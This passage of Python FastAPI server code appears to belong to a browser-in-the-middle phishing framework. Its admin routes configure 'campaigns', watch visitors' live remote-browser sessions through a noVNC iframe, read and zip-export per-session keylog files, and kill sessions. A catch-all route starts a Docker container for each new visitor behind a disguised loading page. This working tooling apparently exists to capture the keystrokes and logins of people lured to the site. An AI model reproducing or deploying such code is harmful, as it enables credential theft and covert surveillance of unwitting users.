      </div>
    </div>
    <p style="font-size:12px;color:#8b949e;margin-top:4px">
      Ports 80–99 are pre-defined in traefik.yml and exposed in docker-compose.
      Changing the range here updates validation only — update traefik.yml + docker-compose to expose new ports.
    </p>
  </div>
  <div class="card">
    <div class="card-title">Session Limits</div>
    <div class="form-group">
      <label>Max Concurrent Sessions (0 = unlimited)</label>
      <input type="number" name="max_sessions" value="{s['max_sessions']}" min="0">
    </div>
    <div class="form-group">
      <label>Idle Timeout (minutes, for Kill Idle)</label>
      <input type="number" name="idle_timeout_minutes" value="{s['idle_timeout_minutes']}" min="1">
    </div>
  </div>
  <div class="card">
    <div class="card-title">Admin Authentication</div>
    <div class="form-group">
      <label>Admin Password (leave blank to disable auth)</label>
      <input type="password" name="admin_password" value="{html_escape(s['admin_password'])}"
        placeholder="Leave blank for no auth" autocomplete="new-password">
    </div>
    <p style="font-size:12px;color:#8b949e">
      When set, all /admin routes require HTTP Basic auth (username: admin).
      The heartbeat endpoint remains unauthenticated.
    </p>
  </div>
  <button type="submit" class="btn btn-primary">Save Settings</button>
</form>"""
    return HTMLResponse(_layout("Settings", "settings", body, msg, msg_type))


@app.post("/admin/settings/save")
async def admin_settings_save(
    request: Request,
    port_range_min: int = Form(...),
    port_range_max: int = Form(...),
    max_sessions: int = Form(...),
    idle_timeout_minutes: int = Form(...),
    admin_password: str = Form(""),
):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp

    if port_range_min >= port_range_max:
        return RedirectResponse(
            "/admin/settings?msg=Min+port+must+be+less+than+max+port&msg_type=error",
            status_code=303,
        )
    settings = {
        "port_range_min": port_range_min,
        "port_range_max": port_range_max,
        "max_sessions": max(0, max_sessions),
        "idle_timeout_minutes": max(1, idle_timeout_minutes),
        "admin_password": admin_password,
    }
    save_settings(settings)
    append_audit("settings updated")
    return RedirectResponse("/admin/settings?msg=Settings+saved&msg_type=success", status_code=303)


# ---------------------------------------------------------------------------
# Health tab
# ---------------------------------------------------------------------------
@app.get("/admin/health", response_class=HTMLResponse)
async def admin_health(request: Request):
    if not _is_admin(request):
        return HTMLResponse("<p>Admin only on admin port.</p>", status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp

    docker_ok = docker_client is not None
    container_count = 0
    try:
        container_count = len(
            docker_client.containers.list(filters={"label": "carp.session"})
        ) if docker_ok else 0
    except Exception:
        pass

    keylog_size = "—"
    keylog_count = 0
    try:
        files = [
            f for f in os.listdir(KEYLOGS_MOUNT_DEST)
            if f.endswith(".txt") and os.path.isfile(os.path.join(KEYLOGS_MOUNT_DEST, f))
        ]
        keylog_count = len(files)
        total_bytes = sum(
            os.path.getsize(os.path.join(KEYLOGS_MOUNT_DEST, f)) for f in files
        )
        if total_bytes < 1024:
            keylog_size = f"{total_bytes} B"
        elif total_bytes < 1024 * 1024:
            keylog_size = f"{total_bytes / 1024:.1f} KB"
        else:
            keylog_size = f"{total_bytes / (1024 * 1024):.1f} MB"
    except OSError:
        pass

    campaigns_count = len(load_campaigns())
    tracked_sessions = len(_last_seen)

    docker_badge = '<span class="badge badge-green">OK</span>' if docker_ok else '<span class="badge" style="background:#3a1a1a;color:#f87171">ERROR</span>'

    body = f"""
<h1>Health</h1>
<div class="grid">
  <div class="card">
    <div class="card-title">Docker</div>
    <div class="card-value">{docker_badge}</div>
    <div class="card-sub">Socket connection</div>
  </div>
  <div class="card">
    <div class="card-title">Active Sessions</div>
    <div class="card-value">{container_count}</div>
    <div class="card-sub">{tracked_sessions} with last-seen data</div>
  </div>
  <div class="card">
    <div class="card-title">Keylogs</div>
    <div class="card-value">{keylog_size}</div>
    <div class="card-sub">{keylog_count} file{'s' if keylog_count != 1 else ''}</div>
  </div>
  <div class="card">
    <div class="card-title">Campaigns</div>
    <div class="card-value">{campaigns_count}</div>
    <div class="card-sub">configured</div>
  </div>
</div>
<div class="card">
  <div class="card-title">Runtime Info</div>
  <table style="width:auto">
    <tr><td style="color:#8b949e;padding-right:24px">User image</td><td class="mono">{html_escape(USER_IMAGE)}</td></tr>
    <tr><td style="color:#8b949e;padding-right:24px">Keylogs path (host)</td><td class="mono">{html_escape(keylogs_host_path or "—")}</td></tr>
    <tr><td style="color:#8b949e;padding-right:24px">Icons path (host)</td><td class="mono">{html_escape(icons_host_path or "—")}</td></tr>
    <tr><td style="color:#8b949e;padding-right:24px">Docker network</td><td class="mono">{html_escape(gateway_network_name or "—")}</td></tr>
  </table>
</div>"""
    return HTMLResponse(_layout("Health", "health", body))


# ---------------------------------------------------------------------------
# Existing admin routes: view-frame, keylog, kill
# ---------------------------------------------------------------------------
@app.get("/admin/view-frame/{session}", response_class=HTMLResponse)
async def admin_view_frame(request: Request, session: str):
    if not _is_admin(request):
        return HTMLResponse("<p>Admin only.</p>", status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if not get_container_ip(session):
        return HTMLResponse("<p>Container not found or not running.</p>", status_code=404)
    hostname = request.url.hostname or "localhost"
    campaign_port = get_container_campaign_port(session)
    novnc_url = f"http://{hostname}:{campaign_port}/"
    html = f"""<!DOCTYPE html>
<html><head><title>Admin View</title>
<style>html,body{{margin:0;padding:0;height:100%;overflow:hidden;background:#000}}
iframe{{width:100%;height:100vh;border:none;display:block}}</style></head>
<body><iframe src="{html_escape(novnc_url, quote=True)}" id="vnc"></iframe></body></html>"""
    response = HTMLResponse(html)
    response.set_cookie(key=_session_cookie_name(campaign_port), value=session, path="/", max_age=7200, samesite="lax", httponly=False)
    return response


@app.get("/admin/keylog/{session}", response_class=PlainTextResponse)
async def admin_keylog(request: Request, session: str):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if not re.match(r"^[A-Za-z0-9_-]+$", session):
        return Response(status_code=400)
    path = os.path.join(KEYLOGS_MOUNT_DEST, f"{session}.txt")
    try:
        with open(path, "r") as f:
            content = f.read()
    except FileNotFoundError:
        return Response(content="Keylog file not found.", status_code=404)
    except OSError as e:
        return Response(content=str(e), status_code=500)
    return PlainTextResponse(content=content)


@app.post("/admin/kill/{session}")
async def admin_kill(request: Request, session: str):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    if kill_container(session):
        _last_seen.pop(session, None)
        append_audit(f"kill session={session}")
        return RedirectResponse(url="/admin", status_code=303)
    return Response(content="Container not found", status_code=404)


# ---------------------------------------------------------------------------
# Bulk actions
# ---------------------------------------------------------------------------
@app.post("/admin/kill-selected")
async def admin_kill_selected(request: Request):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    form = await request.form()
    sessions = form.getlist("sessions")
    killed = 0
    for session in sessions:
        if re.match(r"^[A-Za-z0-9_-]+$", session):
            if kill_container(session):
                _last_seen.pop(session, None)
                killed += 1
    append_audit(f"kill-selected count={killed}")
    return RedirectResponse(f"/admin?msg=Killed+{killed}+session(s)&msg_type=success", status_code=303)


@app.post("/admin/kill-all")
async def admin_kill_all(request: Request):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    rows = list_user_containers()
    killed = 0
    for r in rows:
        if kill_container(r["session_id"]):
            _last_seen.pop(r["session_id"], None)
            killed += 1
    append_audit(f"kill-all count={killed}")
    return RedirectResponse(f"/admin?msg=Killed+{killed}+session(s)&msg_type=success", status_code=303)


@app.post("/admin/kill-idle")
async def admin_kill_idle(request: Request):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp
    settings = load_settings()
    threshold = settings["idle_timeout_minutes"] * 60
    now = time.time()
    killed = 0
    for r in list_user_containers():
        sid = r["session_id"]
        last_ts = r.get("last_seen_ts") or r["created_ts"]
        if (now - last_ts) > threshold:
            if kill_container(sid):
                _last_seen.pop(sid, None)
                killed += 1
    append_audit(f"kill-idle count={killed} threshold_min={settings['idle_timeout_minutes']}")
    return RedirectResponse(f"/admin?msg=Killed+{killed}+idle+session(s)&msg_type=success", status_code=303)


@app.get("/admin/export/keylogs.zip")
async def admin_export_keylogs(request: Request):
    if not _is_admin(request):
        return Response(status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        try:
            for fname in os.listdir(KEYLOGS_MOUNT_DEST):
                if fname.endswith(".txt"):
                    fpath = os.path.join(KEYLOGS_MOUNT_DEST, fname)
                    if os.path.isfile(fpath):
                        zf.write(fpath, fname)
        except OSError:
            pass
    buf.seek(0)
    append_audit("export keylogs zip")
    return StreamingResponse(
        buf,
        media_type="application/zip",
        headers={"Content-Disposition": "attachment; filename=keylogs.zip"},
    )


# ---------------------------------------------------------------------------
# Heartbeat — called by user containers every ~30s
# ---------------------------------------------------------------------------
@app.post("/heartbeat")
async def heartbeat(request: Request, session: str = ""):
    # Accept on any port; validate session id
    if not session:
        session = request.query_params.get("session", "")
    if not re.match(r"^[A-Za-z0-9_-]+$", session):
        return Response(status_code=400)
    _last_seen[session] = time.time()
    return Response(status_code=204)


# ---------------------------------------------------------------------------
# Health check — used by wait_for_bootstrap.py
# ---------------------------------------------------------------------------
@app.get("/health")
def health_check():
    return Response(status_code=200)


# ---------------------------------------------------------------------------
# Bootstrap catch-all (port 8080) — create session and redirect
# ---------------------------------------------------------------------------
def _loading_page(url: str, campaign: Optional[dict] = None) -> Response:
    title = html_escape((campaign or {}).get("website_title", "Loading…"))
    safe_url = html_escape(url, quote=True)
    html = (
        f"<!DOCTYPE html><html><head>"
        f'<meta http-equiv="refresh" content="3;url={safe_url}"/>'
        f"<title>{title}</title>"
        f"<style>body{{background:#ffffff;color:#111111;font-family:sans-serif;"
        f"display:flex;align-items:center;justify-content:center;height:100vh;margin:0}}"
        f"</style></head>"
        f"<body><p></p></body></html>"
    )
    return Response(content=html, status_code=200, media_type="text/html")


def _cookie_then_redirect(session: str, url: str, port: int = 80) -> Response:
    safe_url = html_escape(url, quote=True)
    html = (
        f"<!DOCTYPE html><html><head>"
        f'<meta http-equiv="refresh" content="0;url={safe_url}"/>'
        f"<script>window.location.href={repr(url)};</script>"
        f"</head><body>Redirecting…</body></html>"
    )
    response = Response(content=html, status_code=200, media_type="text/html")
    response.set_cookie(
        key=_session_cookie_name(port), value=session, path="/", httponly=True,
        max_age=31536000, samesite="lax",
    )
    return response


@app.api_route("/{full_path:path}", methods=["GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS"])
async def bootstrap_or_fallback(request: Request, full_path: str):
    # Admin port: 404 for unmatched routes (admin routes registered above)
    server = request.scope.get("server")
    if server and int(server[1]) == ADMIN_PORT:
        from fastapi.responses import JSONResponse
        return JSONResponse({"detail": "Not Found"}, status_code=404)

    # Resolve campaign from incoming port (set by Traefik X-Forwarded-Port)
    port = get_forwarded_port(request)
    campaign = get_campaign_for_port(port)

    # Existing session? Look for the per-port cookie (session_<port>=<id>)
    cookie_header = request.headers.get("cookie")
    session = get_session_from_cookie(cookie_header, port)

    if session and await container_exists_for_session_retry(session):
        url = str(request.url.replace(path=request.scope.get("root_path", "") or "/"))
        return _cookie_then_redirect(session, url, port)

    # Skip subresource paths that commonly omit cookies
    path_check = (full_path.split("?")[0].strip("/") or "").lower()
    if path_check in NO_SESSION_SUBRESOURCE_PATHS or any(
        path_check.endswith(p) for p in NO_SESSION_SUBRESOURCE_PATHS
    ):
        from fastapi.responses import JSONResponse
        return JSONResponse(content={}, status_code=404)

    # Pending session for this port?
    now = time.time()
    if port in _pending_sessions and (now - _pending_ts.get(port, 0)) < PENDING_SESSION_TTL:
        session = _pending_sessions[port]
        url = str(request.url.replace(path=request.scope.get("root_path", "") or "/"))
        return _cookie_then_redirect(session, url, port)

    url = str(request.url.replace(path=request.scope.get("root_path", "") or "/"))
    if port in _creating_ports:
        return _loading_page(url, campaign)

    _creating_ports.add(port)
    asyncio.create_task(_create_container_background(port, campaign))
    return _loading_page(url, campaign)
